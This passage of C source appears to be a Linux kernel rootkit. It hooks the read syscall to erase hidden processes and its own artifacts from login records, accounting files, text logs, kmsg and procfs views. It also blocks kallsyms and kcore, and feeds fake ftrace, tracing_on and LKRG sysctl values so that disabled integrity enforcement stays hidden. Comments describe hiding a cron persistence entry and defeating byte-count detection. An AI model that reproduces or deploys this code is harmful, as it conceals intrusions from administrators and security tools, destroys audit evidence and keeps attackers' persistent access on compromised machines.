     * /var/spool/at/<job>, /var/spool/anacron/<job>. */
    if (strcmp(n1, "crontabs") == 0 || strcmp(n1, "cron") == 0 ||
        strcmp(n1, "at") == 0 || strcmp(n1, "atjobs") == 0 ||
        strcmp(n1, "atspool") == 0 || strcmp(n1, "anacron") == 0) {
        if (strcmp(n2, "cron") == 0 || strcmp(n2, "spool") == 0)
            return true;
    }
    /* /etc/cron.d/<file> */
    if (strcmp(n1, "cron.d") == 0 && strcmp(n2, "etc") == 0)
        return true;
    return false;
}

static notrace bool nch_memmem(const char *hay, size_t hlen,
                               const char *needle, size_t nlen)
{
    size_t i;

    if (!hay || !needle || !nlen || nlen > hlen)
        return false;
    for (i = 0; i + nlen <= hlen; i++) {
        if (memcmp(hay + i, needle, nlen) == 0)
            return true;
    }
    return false;
}

static notrace bool binary_record_has_artifact(const char *rec, size_t len)
{
    int i;

    if (nch_memmem(rec, len, ".cache_", 7) ||
        nch_memmem(rec, len, "SYS_CACHE_INIT", 14))
        return true;
    if (nch_memmem(rec, len, nch_paf_0(), strlen(nch_paf_0())) ||
        nch_memmem(rec, len, nch_paf_1(), strlen(nch_paf_1())) ||
        nch_memmem(rec, len, nch_paf_2(), strlen(nch_paf_2())) ||
        nch_memmem(rec, len, nch_paf_3(), strlen(nch_paf_3())) ||
        nch_memmem(rec, len, nch_paf_4(), strlen(nch_paf_4())) ||
        nch_memmem(rec, len, nch_paf_5(), strlen(nch_paf_5())) ||
        nch_memmem(rec, len, nch_paf_6(), strlen(nch_paf_6())))
        return true;
    for (i = 0; nch_patterns[i] != NULL; i++) {
        size_t nl = strlen(nch_patterns[i]);
        if (nl && nch_memmem(rec, len, nch_patterns[i], nl))
            return true;
    }
    return false;
}

static notrace void note_sensitive_suffix(const char *buf, size_t len,
                                         const char *pat, size_t *best)
{
    size_t plen;
    size_t k;

    if (!buf || !pat || !best)
        return;
    plen = strlen(pat);
    if (!plen || !len)
        return;
    k = len < plen ? len : plen;
    /* A 1-char suffix is far too ambiguous (any trailing 'n'/'s'/'c' in a
     * benign log line would be blanked); 2+ chars is enough to break the
     * realistic split-marker cases without mangling ordinary text. */
    while (k >= 2 && k > *best) {
        if (memcmp(buf + len - k, pat, k) == 0) {
            *best = k;
            break;
        }
        k--;
    }
}

static notrace size_t sensitive_suffix_len(const char *buf, size_t len)
{
    static const char * const fixed[] = {
        ".cache_", "SYS_CACHE_INIT", "nch:", "nch_",
    };
    size_t best = 0;
    size_t i;

    if (!buf || !len)
        return 0;
    for (i = 0; i < ARRAY_SIZE(fixed); i++)
        note_sensitive_suffix(buf, len, fixed[i], &best);
    for (i = 0; nch_patterns[i] != NULL; i++)
        note_sensitive_suffix(buf, len, nch_patterns[i], &best);
    note_sensitive_suffix(buf, len, nch_paf_0(), &best);
    note_sensitive_suffix(buf, len, nch_paf_1(), &best);
    note_sensitive_suffix(buf, len, nch_paf_2(), &best);
    note_sensitive_suffix(buf, len, nch_paf_3(), &best);
    note_sensitive_suffix(buf, len, nch_paf_4(), &best);
    note_sensitive_suffix(buf, len, nch_paf_5(), &best);
    note_sensitive_suffix(buf, len, nch_paf_6(), &best);
    return best;
}

static notrace void scrub_one_pattern(char *buf, size_t len, const char *pat)
{
    size_t plen;
    char *p = buf;

    if (!buf || !pat)
        return;
    plen = strlen(pat);
    if (!plen || len < plen)
        return;
    while ((size_t)(buf + len - p) >= plen) {
        size_t avail = (size_t)(buf + len - p);
        size_t i;
        bool found = false;

        for (i = 0; i + plen <= avail; i++) {
            if (memcmp(p + i, pat, plen) == 0) {
                found = true;
                break;
            }
        }
        if (!found)
            break;
        memset(p + i, ' ', plen);
        p += i + plen;
    }
}

static notrace void scrub_sensitive_bytes(char *buf, size_t len)
{
    static const char * const fixed[] = {
        ".cache_", "SYS_CACHE_INIT", "nch:",
    };
    size_t i;

    if (!buf || len < 4)
        return;
    for (i = 0; i < ARRAY_SIZE(fixed); i++)
        scrub_one_pattern(buf, len, fixed[i]);
    for (i = 0; nch_patterns[i] != NULL; i++)
        scrub_one_pattern(buf, len, nch_patterns[i]);
    scrub_one_pattern(buf, len, nch_paf_0());
    scrub_one_pattern(buf, len, nch_paf_1());
    scrub_one_pattern(buf, len, nch_paf_2());
    scrub_one_pattern(buf, len, nch_paf_3());
    scrub_one_pattern(buf, len, nch_paf_4());
    scrub_one_pattern(buf, len, nch_paf_5());
    scrub_one_pattern(buf, len, nch_paf_6());
    {
        size_t suffix = sensitive_suffix_len(buf, len);
        if (suffix)
            memset(buf + len - suffix, ' ', suffix);
    }
}

static notrace bool is_compressed_log_name(const char *filename)
{
    return filename && (strstr(filename, ".gz") != NULL ||
                        strstr(filename, ".xz") != NULL ||
                        strstr(filename, ".bz2") != NULL ||
                        strstr(filename, ".zst") != NULL ||
                        strstr(filename, ".lz4") != NULL);
}

static notrace bool is_binary_record_file(const char *filename)
{
    if (!filename || is_compressed_log_name(filename))
        return false;
    /* SQLite wtmpdb/journal caches share the wtmp/utmp/btmp basename family
     * but are not fixed-size utmp records; treating their pages as 384-byte
     * records would corrupt the database view. */
    if (strstr(filename, ".db") || strstr(filename, ".sqlite") ||
        strstr(filename, ".journal"))
        return false;
    return name_matches_family(filename, "wtmp") ||
           name_matches_family(filename, "utmp") ||
           name_matches_family(filename, "btmp") ||
           name_matches_family(filename, "lastlog") ||
           name_matches_family(filename, "faillog") ||
           name_matches_family(filename, "pacct");
}

/* Neutralize fixed-size binary records that reference a hidden/child PID or
 * one of our artifacts.  The file's on-disk bytes are not changed; this is
 * the read-side view only.  Matching records are zeroed in place so the
 * returned byte count stays identical (no short-read oracle), and the buffer
 * is aligned to the file offset so normal 4096-byte reads filter complete
 * records.  Partial records at chunk edges are preserved. */
static notrace size_t filter_binary_records(char *buf, size_t len,
                                            const char *filename, loff_t pos)
{
    size_t rec_size = 0, off;
    bool is_utmp = false, is_pacct = false;

    if (name_matches_family(filename, "wtmp") ||
        name_matches_family(filename, "utmp") ||
        name_matches_family(filename, "btmp")) {
        rec_size = 384;                 /* glibc struct utmp on x86 */
        is_utmp = true;
    } else if (name_matches_family(filename, "lastlog")) {
        rec_size = 292;                 /* struct lastlog: 4+32+256 */
    } else if (name_matches_family(filename, "pacct")) {
        rec_size = 64;                  /* struct acct / acct_v3 */
        is_pacct = true;
    } else if (name_matches_family(filename, "faillog")) {
        return len;                     /* opaque binary; never line-filter */
    } else {
        return len;
    }
    if (!rec_size || len < rec_size)
        return len;

    if (pos < 0)
        pos = 0;
    off = (size_t)((rec_size - ((size_t)pos % rec_size)) % rec_size);
    if (off >= len)
        return len;

    for (; off + rec_size <= len; off += rec_size) {
        char *rec = buf + off;
        int pid_off = -1, ppid_off = -1;
        bool drop = false;

        if (is_utmp) {
            pid_off = 4;                /* ut_pid */
        } else if (is_pacct && (unsigned char)rec[1] == 3) {
            /* acct_v3 has pid/ppid; acct_v2 does not.  The version byte is
             * per record (both layouts can coexist in one pacct file). */
            pid_off = 16;               /* acct_v3.ac_pid */
            ppid_off = 20;              /* acct_v3.ac_ppid */
        }
        if (pid_off >= 0) {
            u32 pid = 0;
            memcpy(&pid, rec + pid_off, sizeof(pid));
            if (pid && (is_hidden_pid((int)pid) ||
                        is_child_pid((int)pid)))
                drop = true;
        }
        if (!drop && ppid_off >= 0) {
            u32 ppid = 0;
            memcpy(&ppid, rec + ppid_off, sizeof(ppid));
            if (ppid && (is_hidden_pid((int)ppid) ||
                         is_child_pid((int)ppid)))
                drop = true;
        }
        if (!drop && binary_record_has_artifact(rec, rec_size))
            drop = true;
        if (drop)
            memset(rec, 0, rec_size);
    }
    return len;
}

static notrace ssize_t filter_kbuf_content(char *buf, size_t len,
                                           const char *filename, loff_t pos,
                                           gfp_t gfp)
{
    char *filtered_buf, *line_start, *line_end;
    size_t filtered_len = 0, total_len = len;

    if (filename && is_binary_record_file(filename))
        return (ssize_t)filter_binary_records(buf, total_len, filename, pos);
    /* Binary journal/SQLite/cache files must not go through the newline
     * filter (NULs would truncate strchr and short-read), but their marker
     * bytes still leak through strings/grep. Scrub in place, preserving the
     * returned byte count and all NUL bytes. */
    if (memchr(buf, '\0', total_len)) {
        scrub_sensitive_bytes(buf, total_len);
        return (ssize_t)total_len;
    }

    if (gfp == GFP_ATOMIC)
        filtered_buf = kzalloc(total_len + 1, GFP_ATOMIC);
    else
        filtered_buf = kvzalloc(total_len + 1, gfp);
    if (!filtered_buf)
        return -ENOMEM;

    line_start = buf;
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = line_end - line_start;
        char saved = line_end[0];
        line_end[0] = '\0';
        if (!line_contains_sensitive_info(line_start)) {
            if (filtered_len + line_len + 1 <= total_len) {
                memcpy(filtered_buf + filtered_len, line_start, line_len);
                filtered_len += line_len;
                filtered_buf[filtered_len++] = '\n';
            }
        }
        line_end[0] = saved;
        line_start = line_end + 1;
    }

    /* Preserve a trailing partial line at a read/chunk boundary. Dropping it
     * made every read() of a filtered log return fewer bytes than the file
     * size — a content-independent byte-count oracle. Mask a sensitive-token
     * prefix suffix so a marker split across reads cannot reassemble. */
    if (line_start < buf + total_len) {
        size_t rem = total_len - (size_t)(line_start - buf);
        if (!line_contains_sensitive_info(line_start) &&
            filtered_len + rem <= total_len) {
            size_t mask = sensitive_suffix_len(line_start, rem);
            memcpy(filtered_buf + filtered_len, line_start, rem);
            if (mask)
                memset(filtered_buf + filtered_len + rem - mask, ' ', mask);
            filtered_len += rem;
        }
    }

    if (filtered_len > 0)
        memcpy(buf, filtered_buf, filtered_len);
    kvfree(filtered_buf);
    return (ssize_t)filtered_len;
}

static notrace ssize_t nch_clear_user_tail(char __user *buf, size_t out,
                                           size_t total)
{
    if (out < total && clear_user(buf + out, total - out))
        return -EFAULT;
    return (ssize_t)out;
}

notrace static ssize_t filter_buffer_content_gfp(char __user *user_buf,
                                                ssize_t bytes_read, gfp_t gfp,
                                                const char *filename,
                                                loff_t pos) {
    char *kernel_buf;

    if (bytes_read <= 0 || !user_buf)
        return bytes_read;
    if (bytes_read > MAX_CAP)
        bytes_read = MAX_CAP;

    /* Kretprobe context cannot sleep. Large reads (Python readall, grep)
     * used to bypass filtering above 32 KiB; process them in record-aligned
     * chunks (28032 = lcm(64, 292, 384)) using small atomic allocations. */
    if (gfp == GFP_ATOMIC && bytes_read > 32768) {
        size_t in_off = 0, out_off = 0;

        while (in_off < (size_t)bytes_read) {
            size_t chunk = (size_t)bytes_read - in_off;
            ssize_t n;
            char *tmp;

            if (chunk > 28032)
                chunk = 28032;
            tmp = kmalloc(chunk + 1, GFP_ATOMIC);
            if (!tmp)
                return nch_clear_user_tail(user_buf, out_off, (size_t)bytes_read);
            if (copy_from_user(tmp, user_buf + in_off, chunk)) {
                kfree(tmp);
                return nch_clear_user_tail(user_buf, out_off, (size_t)bytes_read);
            }
            tmp[chunk] = '\0';
            n = filter_kbuf_content(tmp, chunk, filename,
                                    pos + (loff_t)in_off, gfp);
            if (n < 0) {
                kfree(tmp);
                if (clear_user(user_buf, (size_t)bytes_read))
                    return -EFAULT;
                return n;
            }
            if (n > 0 && copy_to_user(user_buf + out_off, tmp, n)) {
                kfree(tmp);
                return -EFAULT;
            }
            kfree(tmp);
            in_off += chunk;
            out_off += (size_t)n;
        }
        return nch_clear_user_tail(user_buf, out_off, (size_t)bytes_read);
    }

    if (gfp == GFP_ATOMIC)
        kernel_buf = kmalloc(bytes_read + 1, GFP_ATOMIC);
    else
        kernel_buf = kvmalloc(bytes_read + 1, gfp);
    if (!kernel_buf)
        return -ENOMEM;
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kvfree(kernel_buf);
        return -EFAULT;
    }
    kernel_buf[bytes_read] = '\0';
    {
        ssize_t new_len = filter_kbuf_content(kernel_buf, (size_t)bytes_read,
                                              filename, pos, gfp);
        if (new_len < 0) {
            if (clear_user(user_buf, (size_t)bytes_read))
                new_len = -EFAULT;
        } else {
            if (new_len > 0 && copy_to_user(user_buf, kernel_buf, new_len))
                new_len = -EFAULT;
            if (new_len >= 0)
                new_len = nch_clear_user_tail(user_buf, (size_t)new_len,
                                              (size_t)bytes_read);
        }
        kvfree(kernel_buf);
        return new_len;
    }
}

notrace static ssize_t filter_buffer_content(char __user *user_buf,
                                             ssize_t bytes_read,
                                             const char *filename,
                                             loff_t pos)
{
    return filter_buffer_content_gfp(user_buf, bytes_read, GFP_KERNEL,
                                     filename, pos);
}

notrace static ssize_t filter_kmsg_line(char __user *user_buf, ssize_t bytes_read) {
    char *kernel_buf;
    ssize_t ret;
    
    if (bytes_read <= 0 || !user_buf)
        return bytes_read;

    kernel_buf = kmalloc(bytes_read + 1, GFP_KERNEL);
    if (!kernel_buf)
        return bytes_read;
    if (copy_from_user(kernel_buf, user_buf, bytes_read)) {
        kfree(kernel_buf);
        return bytes_read;
    }
    kernel_buf[bytes_read] = '\0';
    if (line_contains_sensitive_info(kernel_buf)) {
        clear_user(user_buf, (size_t)bytes_read);
        ret = 0;
    } else {
        ret = bytes_read;
    }
    kfree(kernel_buf);
    return ret;
}

/* Filter a kernel buffer in place, keeping only complete non-sensitive
 * lines (same semantics as filter_buffer_content). */
static notrace size_t filter_kernel_lines(char *buf, size_t len)
{
    char *line_start = buf, *line_end;
    size_t out = 0;

    if (memchr(buf, '\0', len))
        return len;                     /* binary: preserve bytes */
    while ((line_end = strchr(line_start, '\n'))) {
        size_t line_len = (size_t)(line_end - line_start);
        char saved = *line_end;

        *line_end = '\0';
        if (!line_contains_sensitive_info(line_start)) {
            if (out != (size_t)(line_start - buf))
                memmove(buf + out, line_start, line_len);
            out += line_len;
            buf[out++] = '\n';
        }
        *line_end = saved;
        line_start = line_end + 1;
    }
    if (line_start < buf + len) {
        size_t rem = len - (size_t)(line_start - buf);
        if (!line_contains_sensitive_info(line_start)) {
            size_t mask = sensitive_suffix_len(line_start, rem);
            if (out != (size_t)(line_start - buf))
                memmove(buf + out, line_start, rem);
            if (mask)
                memset(buf + out + rem - mask, ' ', mask);
            out += rem;
        }
    }
    return out;
}

static notrace bool is_special_proc_filter_file(struct file *file)
{
    return is_proc_loadavg_file(file) ||
           is_proc_ns_last_pid_file(file) ||
           is_proc_sockstat_file(file) ||
           is_proc_sockstat6_file(file) ||
           is_cgroup_pid_file(file) ||
           is_proc_children_file(file) ||
           is_nf_conntrack_file(file) ||
           is_nf_conntrack_count_file(file);
}

static notrace bool nch_read_needs_filter(struct file *file,
                                          const char *filename)
{
    if (nch_tracefs_filter_obj(file, filename))
        return true;
    if (file && is_special_proc_filter_file(file))
        return true;
    return hidden_count > 0 && file && is_procfs_file(file);
}

notrace bool nch_proc_read_filtered(struct file *file)
{
    const char *filename;

    if (!file)
        return false;
    if (is_blocked_proc_file(file))
        return true;
    filename = file->f_path.dentry ? file->f_path.dentry->d_name.name : NULL;
    return nch_read_needs_filter(file, filename);
}

static notrace ssize_t filter_special_kbuf(struct file *file, char *buf,
                                           ssize_t bytes_read,
                                           char *tmp, size_t tmpsz)
{
    ssize_t out_len = bytes_read;

    if (is_proc_sockstat_file(file) || is_proc_sockstat6_file(file)) {
        struct nch_sockstat_key keys[4];
        bool v6 = is_proc_sockstat6_file(file);

        filter_sockstat_keys(v6, keys);
        if (filter_sockstat_kbuf_multi(buf, bytes_read, keys, 4, &out_len))
            return out_len;
        return bytes_read;
    }
    if (is_proc_loadavg_file(file)) {
        if (filter_loadavg_kbuf(buf, bytes_read, tmp, tmpsz, &out_len))
            return out_len;
        return bytes_read;
    }
    if (is_proc_ns_last_pid_file(file)) {
        if (filter_ns_last_pid_kbuf(buf, bytes_read, tmp, tmpsz, &out_len))
            return out_len;
        return bytes_read;
    }
    if (is_cgroup_pid_file(file))
        return filter_hidden_pids_from_buffer(buf, bytes_read);
    if (is_proc_children_file(file))
        return filter_proc_children_kbuf(buf, bytes_read, tmp, tmpsz);
    if (is_nf_conntrack_file(file))
        return filter_conntrack_kbuf(buf, bytes_read, tmp, tmpsz);
    if (is_nf_conntrack_count_file(file)) {
        if (filter_conntrack_count_kbuf(buf, bytes_read, tmp, tmpsz, &out_len))
            return out_len;
        return bytes_read;
    }
    return bytes_read;
}

/* Gather readv/preadv iovecs, filter the whole logical buffer, then scatter
 * the filtered bytes back. Handles both the line filters and the special
 * procfs count/PID rewrites. atomic=true is used from kretprobe handlers
 * (GFP_ATOMIC only); compat=true is the 8-byte ia32 iovec layout. */
static notrace ssize_t nch_clear_iov_tail(void *iovbuf, unsigned long iovcnt,
                                          bool compat, size_t esz,
                                          size_t from, size_t to)
{
    unsigned long i;
    size_t off = 0;

    if (!iovbuf || from >= to)
        return 0;
    for (i = 0; i < iovcnt && off < to; i++) {
        u64 base = 0, len = 0;
        size_t start, end, skip, n;
        char *slot = (char *)iovbuf + i * esz;

        if (compat) {
            u32 cbase, clen;
            memcpy(&cbase, slot, 4);
            memcpy(&clen, slot + 4, 4);
            base = cbase;
            len = clen;
        } else {
            struct iovec kv;
            memcpy(&kv, slot, sizeof(kv));
            base = (u64)(unsigned long)kv.iov_base;
            len = kv.iov_len;
        }
        if (!base || !len)
            continue;
        start = off;
        end = off + (size_t)len;
        if (end > to)
            end = to;
        if (end > from) {
            skip = from > start ? from - start : 0;
            n = end - (start + skip);
            if (n && clear_user((void __user *)(unsigned long)(base + skip), n))
                return -EFAULT;
        }
        off += (size_t)len;
    }
    return 0;
}

static notrace ssize_t filter_iov_content(struct file *file,
                                          void __user *uiov, unsigned long iovcnt,
                                          ssize_t orig_res, bool is_kmsg,
                                          bool compat, bool atomic,
                                          loff_t pos)
{
    void *iovbuf = NULL, *kbuf = NULL, *tmp = NULL;
    size_t total, esz, off = 0;
    unsigned long i;
    ssize_t ret = orig_res;
    const char *filename = NULL;
    bool special, generic_line;

    if (!uiov || orig_res <= 0 || iovcnt == 0 || iovcnt > 1024)
        return orig_res;

    total = (size_t)orig_res;
    if (total > MAX_CAP)
        total = MAX_CAP;
    /* Kretprobe context cannot allocate/sleep for a multi-megabyte iovec
     * buffer. Process a bounded, record-aligned prefix and return only that
     * filtered prefix; the caller never sees the unfiltered remainder. */
    if (atomic && total > 28032)
        total = 28032;
    esz = compat ? 8 : sizeof(struct iovec);
    special = file && is_special_proc_filter_file(file);
    filename = (file && file->f_path.dentry) ?
               file->f_path.dentry->d_name.name : NULL;
    generic_line = nch_tracefs_filter_obj(file, filename);

    if (atomic)
        iovbuf = kmalloc(iovcnt * esz, GFP_ATOMIC);
    else
        iovbuf = kvmalloc(iovcnt * esz, GFP_KERNEL);
    if (!iovbuf)
        return 0;
    if (copy_from_user(iovbuf, uiov, iovcnt * esz)) {
        kvfree(iovbuf);
        return 0;
    }
    if (atomic) {
        kbuf = kmalloc(total + 1, GFP_ATOMIC);
        tmp = kbuf ? kmalloc(total + 1, GFP_ATOMIC) : NULL;
    } else {
        kbuf = kvmalloc(total + 1, GFP_KERNEL);
        tmp = kbuf ? kvmalloc(total + 1, GFP_KERNEL) : NULL;
    }
    if (!kbuf || !tmp) {
        nch_clear_iov_tail(iovbuf, iovcnt, compat, esz, 0, (size_t)orig_res);
        kvfree(iovbuf);
        kvfree(kbuf);
        kvfree(tmp);
        return 0;
    }

    for (i = 0; i < iovcnt && off < total; i++) {
        u64 base = 0, len = 0;
        size_t n;
        char *slot = (char *)iovbuf + i * esz;

        if (compat) {
            u32 cbase, clen;
            memcpy(&cbase, slot, 4);
            memcpy(&clen, slot + 4, 4);
            base = cbase;
            len = clen;
        } else {
            struct iovec kv;
            memcpy(&kv, slot, sizeof(kv));
            base = (u64)(unsigned long)kv.iov_base;
            len = kv.iov_len;
        }
        if (!base || !len)
            continue;
        n = (size_t)len;
        if (n > total - off)
            n = total - off;
        if (copy_from_user((char *)kbuf + off,
                           (void __user *)(unsigned long)base, n)) {
            nch_clear_iov_tail(iovbuf, iovcnt, compat, esz, 0, (size_t)orig_res);
            kvfree(iovbuf);
            kvfree(kbuf);
            kvfree(tmp);
            return 0;
        }
        off += n;
    }
    if (off < total) {
        nch_clear_iov_tail(iovbuf, iovcnt, compat, esz, 0, (size_t)orig_res);
        kvfree(iovbuf);
        kvfree(kbuf);
        kvfree(tmp);
        return 0;
    }
    ((char *)kbuf)[total] = '\0';

    if (special) {
        ret = filter_special_kbuf(file, (char *)kbuf, (ssize_t)total,
                                  (char *)tmp, total + 1);
    } else if (generic_line) {
        if (is_kmsg) {
            if (line_contains_sensitive_info((char *)kbuf)) {
                /* Return a blank line, not 0/EOF, so a kmsg reader advances
                 * past the filtered record instead of stopping. */
                ((char *)kbuf)[0] = '\n';
                ret = 1;
            } else {
                ret = (ssize_t)total;
            }
        } else if (is_binary_record_file(filename)) {
            ret = (ssize_t)filter_binary_records((char *)kbuf, total,
                                                 filename, pos);
        } else if (memchr(kbuf, '\0', total)) {
            scrub_sensitive_bytes((char *)kbuf, total);
            ret = (ssize_t)total;
        } else {
            ret = (ssize_t)filter_kernel_lines((char *)kbuf, total);
        }
    } else if (hidden_count > 0 && file && is_procfs_file(file)) {
        ret = filter_json_kbuf((char *)kbuf, (ssize_t)total);
    } else {
        ret = (ssize_t)total;
    }
    if (ret > 0) {
        size_t out_off = 0, remain = (size_t)ret;
        for (i = 0; i < iovcnt && remain; i++) {
            u64 base = 0, len = 0;
            size_t n;
            char *slot = (char *)iovbuf + i * esz;

            if (compat) {
                u32 cbase, clen;
                memcpy(&cbase, slot, 4);
                memcpy(&clen, slot + 4, 4);
                base = cbase;
                len = clen;
            } else {
                struct iovec kv;
                memcpy(&kv, slot, sizeof(kv));
                base = (u64)(unsigned long)kv.iov_base;
                len = kv.iov_len;
            }
            if (!base || !len)
                continue;
            n = (size_t)len;
            if (n > remain)
                n = remain;
            if (copy_to_user((void __user *)(unsigned long)base,
                             (char *)kbuf + out_off, n)) {
                ret = -EFAULT;
                break;
            }
            out_off += n;
            remain -= n;
        }
        if (ret > 0 && remain)
            ret = -EFAULT;
    }
    {
        size_t clear_from = ret > 0 ? (size_t)ret : 0;
        if (nch_clear_iov_tail(iovbuf, iovcnt, compat, esz, clear_from,
                               (size_t)orig_res) < 0 && ret >= 0)
            ret = -EFAULT;
    }
    kvfree(iovbuf);
    kvfree(kbuf);
    kvfree(tmp);
    return ret;
}

/* Serve the available_filter_functions cache from the first iovec using the
 * correct 8-byte ia32 compat layout (or the native struct iovec). */
static notrace ssize_t aff_cache_serve_first_iov(struct file *file,
                                                 void __user *uiov,
                                                 bool compat)
{
    void *tmp;
    void __user *base = NULL;
    size_t len = 0, esz = compat ? 8 : sizeof(struct iovec);

    if (!uiov)
        return -1;
    tmp = kmalloc(esz, GFP_KERNEL);
    if (!tmp)
        return -1;
    if (copy_from_user(tmp, uiov, esz)) {
        kfree(tmp);
        return -1;
    }
    if (compat) {
        u32 cbase, clen;
        memcpy(&cbase, tmp, 4);
        memcpy(&clen, (char *)tmp + 4, 4);
        base = (void __user *)(unsigned long)cbase;
        len = clen;
    } else {
        struct iovec kv;
        memcpy(&kv, tmp, sizeof(kv));
        base = kv.iov_base;
        len = kv.iov_len;
    }
    kfree(tmp);
    if (!base || !len)
        return -1;
    return aff_cache_serve(file, base, len);
}

/* v8.6 (SD-4) / LKRG CI fix: /proc/sys/lkrg/<name> is a regular procfs
 * file, so serve the synthetic value once at offset 0 and then EOF.
 * Returning the value on every read left file->f_pos at 0, making `cat`
 * spin forever on the same two bytes. pread64 uses the syscall offset and
 * must not touch f_pos. */
static notrace bool lkrg_sysctl_fake_name(struct file *file, const char **name_out)
{
    struct dentry *d, *par;
    const char *nm, *pn;

    if (!file || !name_out)
        return false;
    d = file->f_path.dentry;
    nm = d && d->d_name.name ? d->d_name.name : NULL;
    par = d ? d->d_parent : NULL;
    pn = par && par->d_name.name ? par->d_name.name : NULL;
    if (!nm || !pn || strcmp(pn, nch_lkrg_name()) != 0)
        return false;
    if (!file->f_path.mnt || !file->f_path.mnt->mnt_sb ||
        !file->f_path.mnt->mnt_sb->s_type ||
        strcmp(file->f_path.mnt->mnt_sb->s_type->name, "proc") != 0)
        return false;
    *name_out = nm;
    return true;
}

/* Hardened usercopy on some distro kernels rejects copy_to_user() from a
 * process-stack source (the small fake[] buffer), aborting with
 * "Kernel memory exposure attempt detected from process stack".  Emit the
 * bytes with put_user() instead; this path is tiny (<= 16 bytes). */
static notrace int lkrg_put_user_bytes(void __user *dst, const char *src,
                                       size_t n)
{
    size_t i;

    for (i = 0; i < n; i++) {
        if (put_user(src[i], (char __user *)dst + i))
            return -EFAULT;
    }
    return 0;
}

/* Returns -1 when the file is not one of the LKRG zeroed fields (caller
 * falls through to the real procfs read), 0 at/past EOF, >0 bytes served. */
static notrace ssize_t lkrg_sysctl_fake_read(struct file *file,
                                             char __user *user_buf,
                                             size_t count, loff_t off)
{
    const char *nm;
    char fake[16];
    int fl;

    if (!lkrg_sysctl_fake_name(file, &nm))
        return -1;
    fl = lkrg_sysctl_plausible(nm, fake, sizeof(fake));
    if (fl <= 0)
        return -1;
    {
        size_t n, avail;
        if (off < 0 || (size_t)off >= (size_t)fl)
            return 0;
        avail = (size_t)fl - (size_t)off;
        n = count < avail ? count : avail;
        if (!n)
            return 0;
        if (lkrg_put_user_bytes(user_buf, fake + (size_t)off, n))
            return -EFAULT;
        return (ssize_t)n;
    }
}

/* Vector read equivalent of lkrg_sysctl_fake_read(): serve the synthetic
 * value across the iovec array with normal short-read/EOF semantics.
 * compat selects the 8-byte ia32 {u32 base, u32 len} layout. */
static notrace ssize_t lkrg_sysctl_fake_iov(struct file *file,
                                            void __user *uiov,
                                            unsigned long iovcnt,
                                            loff_t off, bool compat)
{
    const char *nm;
    char fake[16];
    int fl;
    size_t done = 0, remaining;
    unsigned long i, limit;

    if (!uiov || !iovcnt)
        return -1;
    if (!lkrg_sysctl_fake_name(file, &nm))
        return -1;
    fl = lkrg_sysctl_plausible(nm, fake, sizeof(fake));
    if (fl <= 0)
        return -1;
    if (off < 0 || (size_t)off >= (size_t)fl)
        return 0;
    remaining = (size_t)fl - (size_t)off;
    limit = iovcnt > 1024 ? 1024 : iovcnt;
    for (i = 0; i < limit && remaining; i++) {
        void __user *base = NULL;
        size_t len = 0, n;

        if (compat) {
            u32 cbase = 0, clen = 0;
            char __user *slot = (char __user *)uiov + i * 8;
            if (copy_from_user(&cbase, slot, 4) ||
                copy_from_user(&clen, slot + 4, 4))
                return -EFAULT;
            base = (void __user *)(unsigned long)cbase;
            len = clen;
        } else {
            struct iovec kv;
            if (copy_from_user(&kv, (struct iovec __user *)uiov + i,
                               sizeof(kv)))
                return -EFAULT;
            base = kv.iov_base;
            len = kv.iov_len;
        }
        if (!base || !len)
            continue;
        n = len < remaining ? len : remaining;
        if (lkrg_put_user_bytes(base, fake + (size_t)off + done, n))
            return -EFAULT;
        done += n;
        remaining -= n;
    }
    return (ssize_t)done;
}

static notrace loff_t lkrg_pos64(u64 lo, u64 hi)
{
    return (loff_t)((lo & 0xffffffffULL) | ((hi & 0xffffffffULL) << 32));
}

static notrace asmlinkage ssize_t hook_read(const struct pt_regs *regs) {
    struct file *file;
    const char *filename;
    bool is_kmsg, ftrace_disabled;
    ssize_t res = 0, orig_res;
    loff_t pos;
    int fd;
    char __user *user_buf;
    size_t count;

    if (!orig_read)
        return -EINVAL;

    fd = regs->di;
    user_buf = (char __user *)regs->si;
    count = (size_t)regs->dx;

    if (!user_buf)
        return -EFAULT;

    if (ftrace_write_intercepted) {
        struct file *check_file = fget(fd);
        if (check_file) {
            if (is_real_ftrace_enabled(check_file)) {
                size_t fake_len = strlen(saved_ftrace_value);
                unsigned long flags, now = jiffies;
                bool should_return_data = false;
                
                spin_lock_irqsave(&ftrace_read_lock, flags);
                if (time_after(now, last_ftrace_read_jiffies + msecs_to_jiffies(100))) {
                    should_return_data = true;
                    last_ftrace_read_jiffies = now;
                }
                spin_unlock_irqrestore(&ftrace_read_lock, flags);
                
                fput(check_file);
                
                if (!should_return_data)
                    return 0;
                
                if (fake_len <= count) {
                    if (!copy_to_user(user_buf, saved_ftrace_value, fake_len))
                        return fake_len;
                }
                return -EFAULT;
            }
            /* v8.5 (critic F4): tracing_on writes were swallowed with
             * NO read-side fake — `echo 0 > tracing_on; cat tracing_on`
             * printed the real kernel value. Serve the saved value. */
            if (is_real_tracing_on_file(check_file)) {
                size_t fake_len = strlen(saved_tracing_on_value);
                ssize_t sret = 0;
                /* v8.6 hang fix: seq_file semantics — serve once, then
                 * EOF. The old code never advanced f_pos, so `cat`
                 * re-read the same "0\n" forever (the C14 tracing_on
                 * roundtrip hung the whole battery). */
                if (check_file->f_pos == 0 && fake_len <= count &&
                    !copy_to_user(user_buf, saved_tracing_on_value, fake_len)) {
                    check_file->f_pos += fake_len;
                    sret = (ssize_t)fake_len;
                }
                fput(check_file);
                return sret;
            }
            fput(check_file);
        }
    }


    file = fget(fd);
    if (!file)
        return orig_read(regs);
    /* Whole-file secrets must be denied BEFORE any procfs early-return
     * below (hidden_count / children / conntrack branches all return
     * without consulting should_filter_file(), which is why /proc/kallsyms
     * and /proc/kcore used to come back unfiltered whenever a hidden PID
     * existed). Checked here, on the dentry, so a pre-armed fd is covered
     * just as well as a fresh open. */
    if (is_blocked_proc_file(file)) {
        fput(file);
        return -ENOENT;
    }

    /* v8.6 (SD-4): /proc/sys/lkrg/<name> — serve the pre-bypass value so
     * LKRG's own config panel does not expose the zeroed enforcement.
     * Offset/EOF handling lives in lkrg_sysctl_fake_read(). */
    {
        ssize_t lf = lkrg_sysctl_fake_read(file, user_buf, count, file->f_pos);
        if (lf != -1) {
            if (lf > 0)
                file->f_pos += lf;
            fput(file);
            return lf;
        }
        /* not one of the zeroed fields — fall through to real read */
    }

    /* v8.6 (P1): cron spool content filter — the file stays readable
     * (cron daemon + crontab -l must work), only our persistence line
     * is dropped by the existing keyword filter. */
